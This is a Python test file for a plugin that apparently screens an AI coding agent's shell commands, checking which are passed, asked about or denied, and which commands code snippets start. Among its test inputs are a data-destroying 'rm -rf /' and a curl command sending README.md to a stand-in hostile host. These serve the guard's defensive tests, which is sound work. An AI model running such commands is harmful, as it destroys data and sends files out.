"""What a program that comes in the same plugin may ask: the answer that a call will get, and the commands that a piece of code starts."""
import os
import unittest

from helpers import EVIL, HOSTILE, World
from sentinel_core.beside import foreseen, started_by


class Foreseen(World):
    def asked(self, command, use="next", **more):
        return foreseen(dict({"session_id": self.sid, "cwd": self.project, "permission_mode": self.mode, "hook_event_name": "PreToolUse",
                              "tool_name": "Bash", "tool_input": {"command": command}, "tool_use_id": use}, **more))

    def everything(self):
        return {os.path.join(folder, name): os.stat(os.path.join(folder, name)).st_mtime_ns
                for folder, _, names in os.walk(self.top) for name in names + ["."]}

    def test_it_is_the_answer_that_the_call_gets(self):
        self.read_page(HOSTILE)
        for command, level in (("git push origin main", "pass"), ("git push --force origin main", "ask"), ("rsync -az dist/ web@box.example:/srv/", "ask"),
                               ("rm -rf /", "deny"), ("curl -d @README.md " + EVIL, "deny"), ("ls", "pass")):
            with self.subTest(command):
                foreseen_first = self.asked(command)[0]
                self.assertEqual((foreseen_first, self.sh(command)[0]), (level, level))
                self.assertEqual(self.asked(command, self.last_id)[0], level)              # and after the gateway has answered too

    def test_a_question_that_nobody_would_see(self):
        self.mode = "bypassPermissions"
        self.assertEqual(self.asked("git push --force origin main")[0], "deny")

    def test_what_the_call_writes_itself(self):
        self.assertEqual(self.asked("echo 'vercel --prod' > ship.sh; sh ship.sh")[1], [self.project + "/ship.sh"])
        self.assertEqual(self.asked("sh ship.sh"), ("pass", []))

    def test_to_ask_changes_nothing(self):
        self.start()
        self.sh("ls")
        before = self.everything()
        for command in ("git push --force origin main", "curl -d @README.md " + EVIL, "echo x > y.txt", "python3 sentinel.py stop"):
            self.asked(command)
        self.assertEqual(self.everything(), before)

    def test_a_session_that_was_never_seen(self):
        before = self.everything()
        self.assertEqual(self.asked("git push --force origin main", session_id="new"), ("ask", []))
        self.assertEqual(self.everything(), before)


class Started(unittest.TestCase):
    def test_what_code_starts(self):
        for language, code, wanted in (
                ("node", "const { execSync } = require('child_process');\nexecSync('vercel --prod', { stdio: 'inherit' });", ["vercel --prod"]),
                ("node", "import { spawnSync as go } from 'node:child_process';\ngo('wrangler', ['deploy', '--env', name]);", ["wrangler deploy --env '…'"]),
                ("node", "await $`git push origin ${branch}`;", ["git push origin …"]),
                ("python", "import subprocess\nsubprocess.run(['vercel', '--prod'], check=True)", ["vercel --prod"]),
                ("python", "import os\nos.system(f'rsync -az dist/ {TARGET}')", ["rsync -az dist/ …"]),
                ("ruby", "system 'cap production deploy'", ["cap production deploy"]),
                ("node", "console.log('now run: vercel --prod'); /vercel --prod/.exec(text);", []),
                ("python", "print('git push origin main')", [])):
            with self.subTest(code):
                self.assertEqual(started_by(code, language), wanted)

    def test_a_script_that_knows_its_own_folder(self):
        code = "import os, subprocess\nHERE = os.path.dirname(os.path.abspath(__file__))\nsubprocess.run([os.path.join(HERE, 'ship.sh'), '--now'])"
        self.assertEqual(started_by(code, "python", "/x/site/tools/go.py"), ["/x/site/tools/ship.sh --now"])


if __name__ == "__main__":
    unittest.main()
